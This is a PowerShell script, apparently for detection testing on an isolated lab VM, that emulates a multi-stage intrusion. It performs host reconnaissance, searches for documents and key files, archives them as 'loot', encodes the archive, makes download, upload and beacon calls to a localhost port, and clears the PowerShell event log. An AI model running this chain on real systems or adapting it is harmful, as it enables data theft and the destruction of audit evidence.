# Scripted multi-stage intrusion chains (not Atomic Red Team), run on the isolated lab VM.
# One chain per file, so that a Defender block of one chain does not stop the others. Each chain mimics an intrusion seen in public reports: stages run minutes apart, traces are left in place.
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$w = 'C:\Users\Public\Libraries\upd'; New-Item -ItemType Directory -Force $w | Out-Null
function Stage($n, [scriptblock]$b) { Write-Output "stage: $n"; try { & $b 2>&1 | Out-Null } catch { Write-Output "  error: $($_.Exception.Message)" }; Start-Sleep -Seconds (Get-Random -Min 20 -Max 50) }
function Enc($s) { [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

  Stage 'host and domain recon' { ipconfig /all; arp -a; netstat -ano; route print; net share; net view; whoami /groups; wmic qfe list; reg query 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall' }
  Stage 'av and software enum' { Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct; Get-Process | Select Name,Path; dir C:\Users\*\Documents -Recurse -EA 0 -Include *.docx,*.xlsx,*.kdbx,*.pem | select -First 100 }
  Stage 'collect and archive' { $s="$w\loot"; New-Item -ItemType Directory -Force $s|Out-Null; Get-ChildItem C:\Users -Recurse -Include *.txt,*.docx,*.pdf -EA 0|select -First 60|Copy-Item -Destination $s -EA 0; Compress-Archive "$s\*" "$w\data.zip" -Force }
  Stage 'encode and stage exfil' { certutil -encode "$w\data.zip" "$w\data.b64"; bitsadmin /transfer j /download /priority low http://127.0.0.1:9/x.bin "$w\x.bin"; curl.exe -s -m 5 -T "$w\data.zip" http://127.0.0.1:9/up; Invoke-WebRequest http://127.0.0.1:9/beacon -TimeoutSec 3 }
  Stage 'cleanup attempt' { Remove-Item "$w\loot" -Recurse -Force; del "$w\data.zip"; wevtutil cl 'Microsoft-Windows-PowerShell/Operational' }
Write-Output 'done'
